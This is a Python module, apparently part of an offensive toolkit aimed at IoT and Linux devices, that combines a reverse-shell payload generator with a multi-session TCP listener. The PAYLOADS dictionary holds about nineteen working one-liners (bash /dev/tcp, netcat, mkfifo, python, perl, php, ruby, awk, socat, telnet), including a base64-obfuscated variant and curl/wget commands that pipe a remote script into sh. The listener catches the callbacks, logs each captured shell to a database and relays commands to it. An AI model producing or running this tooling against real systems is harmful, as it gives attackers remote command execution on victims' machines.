"""
reverse_shell.py — Reverse shell listener + payload generator.

Listener:  Starts a TCP listener on a local port, accepts callbacks,
           provides interactive I/O via SocketIO relay.

Payloads:  Generates one-liner reverse shells for common interpreters
           found on IoT/Linux boxes (bash, busybox nc, python, perl,
           /dev/tcp, lua, awk, socat, php, ruby, mknod-backpipe).

Public API:
    generate_payload(lhost, lport, shell='bash') -> str
    list_payloads() -> list[str]
    start_listener(port, callback=None) -> Listener
    stop_listener(listener_id) -> bool
    get_listeners() -> list[dict]
"""
from __future__ import annotations

import base64
import json
import select
import socket
import threading
import time
from datetime import datetime

from database import add_shell, update_shell_status, log_scan

# =====================================================================
#  Payload templates — {LHOST} and {LPORT} will be substituted
# =====================================================================
PAYLOADS = {
    'bash': "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
    'bash-b64': "echo {B64}|base64 -d|bash",
    'busybox-nc': "busybox nc {LHOST} {LPORT} -e /bin/sh",
    'nc-mkfifo': "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
    'nc-e': "nc -e /bin/sh {LHOST} {LPORT}",
    'python': "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    'python3': "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    'perl': "perl -e 'use Socket;$i=\"{LHOST}\";$p={LPORT};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\")}};'",
    'php': "php -r '$sock=fsockopen(\"{LHOST}\",{LPORT});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    'ruby': "ruby -rsocket -e'f=TCPSocket.open(\"{LHOST}\",{LPORT}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    'lua': "lua -e 'local s=require(\"socket\");local t=s.tcp();t:connect(\"{LHOST}\",{LPORT});os.execute(\"/bin/sh -i <&3 >&3 2>&3\")'",
    'socat': "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{LHOST}:{LPORT}",
    'awk': "awk 'BEGIN{{s=\"/inet/tcp/0/{LHOST}/{LPORT}\";while(42){{printf \"> \" |& s;s |& getline c;if(c){{while((c |& getline)>0) print $0 |& s;close(c)}}}}}' /dev/null",
    'devtcp': "/bin/sh -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
    'mknod': "mknod /tmp/bp p && /bin/sh 0</tmp/bp | nc {LHOST} {LPORT} 1>/tmp/bp",
    'telnet': "TF=$(mktemp -u); mkfifo $TF && telnet {LHOST} {LPORT} 0<$TF | /bin/sh 1>$TF",
    'wget-exec': "wget -qO- http://{LHOST}:{LPORT}/shell.sh | sh",
    'curl-exec': "curl -s http://{LHOST}:{LPORT}/shell.sh | sh",
}


def list_payloads():
    return list(PAYLOADS.keys())


def generate_payload(lhost: str, lport: int, shell: str = 'bash') -> str:
    """Return a one-liner reverse shell string."""
    tpl = PAYLOADS.get(shell)
    if not tpl:
        return f'# unknown shell type: {shell}'
    raw = tpl.replace('{LHOST}', lhost).replace('{LPORT}', str(lport))
    if '{B64}' in raw:
        inner = f'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'
        b64 = base64.b64encode(inner.encode()).decode()
        raw = raw.replace('{B64}', b64)
    return raw


# =====================================================================
#  Listener — accepts reverse shell callbacks
# =====================================================================
_listeners: dict[int, 'Listener'] = {}
_listener_lock = threading.Lock()
_lid_counter = 0


class Listener:
    def __init__(self, port: int, bind_ip: str = '0.0.0.0', callback=None):
        global _lid_counter
        _lid_counter += 1
        self.id = _lid_counter
        self.port = port
        self.bind_ip = bind_ip
        self.callback = callback  # fn(event, data)
        self.sessions: dict[int, dict] = {}
        self._sock: socket.socket | None = None
        self._thread: threading.Thread | None = None
        self._running = False
        self._sid_counter = 0

    def start(self):
        if self._running:
            return
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self.bind_ip, self.port))
        self._sock.listen(32)
        self._sock.settimeout(1.0)
        self._running = True
        self._thread = threading.Thread(target=self._accept_loop, daemon=True)
        self._thread.start()
        log_scan('reverse_shell', f'0.0.0.0:{self.port}', 'listener_start',
                 f'id={self.id}', 1)

    def stop(self):
        self._running = False
        for sid, sess in list(self.sessions.items()):
            try:
                sess['socket'].close()
            except Exception:
                pass
        self.sessions.clear()
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass
        log_scan('reverse_shell', f'0.0.0.0:{self.port}', 'listener_stop',
                 f'id={self.id}', 1)

    def _accept_loop(self):
        while self._running:
            try:
                conn, addr = self._sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            self._sid_counter += 1
            sid = self._sid_counter
            now = datetime.now().isoformat()
            db_id = add_shell(ip=addr[0], port=addr[1],
                              shell_type='reverse', listener_port=self.port,
                              protocol='tcp', notes=f'listener {self.id}')
            sess = {
                'sid': sid, 'ip': addr[0], 'remote_port': addr[1],
                'socket': conn, 'db_id': db_id, 'connected_at': now,
            }
            self.sessions[sid] = sess
            threading.Thread(target=self._read_loop,
                             args=(sid,), daemon=True).start()
            if self.callback:
                self.callback('new_shell', {
                    'listener_id': self.id, 'session_id': sid,
                    'ip': addr[0], 'port': addr[1],
                    'listener_port': self.port,
                })
            log_scan('reverse_shell', addr[0], 'callback',
                     f'port={addr[1]} listener={self.id}', 1)

    def _read_loop(self, sid):
        sess = self.sessions.get(sid)
        if not sess:
            return
        conn = sess['socket']
        conn.settimeout(0.5)
        while self._running and sid in self.sessions:
            try:
                data = conn.recv(4096)
                if not data:
                    break
                text = data.decode('utf-8', errors='replace')
                if self.callback:
                    self.callback('shell_data', {
                        'listener_id': self.id, 'session_id': sid,
                        'ip': sess['ip'], 'data': text,
                    })
            except socket.timeout:
                continue
            except Exception:
                break
        # Session ended
        self.sessions.pop(sid, None)
        try:
            conn.close()
        except Exception:
            pass
        if sess.get('db_id'):
            update_shell_status(sess['db_id'], 'dead')
        if self.callback:
            self.callback('shell_closed', {
                'listener_id': self.id, 'session_id': sid,
                'ip': sess['ip'],
            })

    def send(self, sid: int, data: str):
        sess = self.sessions.get(sid)
        if not sess:
            return False
        try:
            sess['socket'].sendall(data.encode())
            return True
        except Exception:
            return False

    def info(self):
        return {
            'id': self.id, 'port': self.port, 'bind': self.bind_ip,
            'running': self._running,
            'sessions': [
                {'sid': s['sid'], 'ip': s['ip'], 'remote_port': s['remote_port'],
                 'connected_at': s['connected_at']}
                for s in self.sessions.values()
            ],
        }


# =====================================================================
#  Module-level helpers
# =====================================================================
def start_listener(port: int, bind_ip: str = '0.0.0.0', callback=None) -> Listener:
    with _listener_lock:
        if port in _listeners and _listeners[port]._running:
            return _listeners[port]
        lst = Listener(port, bind_ip, callback)
        lst.start()
        _listeners[port] = lst
        return lst


def stop_listener(port_or_id: int) -> bool:
    with _listener_lock:
        # Try by port first
        if port_or_id in _listeners:
            _listeners[port_or_id].stop()
            del _listeners[port_or_id]
            return True
        # Try by id
        for port, lst in list(_listeners.items()):
            if lst.id == port_or_id:
                lst.stop()
                del _listeners[port]
                return True
    return False


def get_listeners() -> list[dict]:
    with _listener_lock:
        return [lst.info() for lst in _listeners.values()]


def get_listener(port: int):
    with _listener_lock:
        return _listeners.get(port)


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 2:
        print('usage: reverse_shell.py <listen_port> | reverse_shell.py gen <lhost> <lport> [type]')
        sys.exit(1)
    if sys.argv[1] == 'gen':
        lh = sys.argv[2]
        lp = int(sys.argv[3])
        st = sys.argv[4] if len(sys.argv) > 4 else 'bash'
        print(generate_payload(lh, lp, st))
    else:
        port = int(sys.argv[1])
        print(f'[*] Starting listener on :{port}')
        lst = start_listener(port, callback=lambda t, d: print(f'[{t}] {d}'))
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            lst.stop()
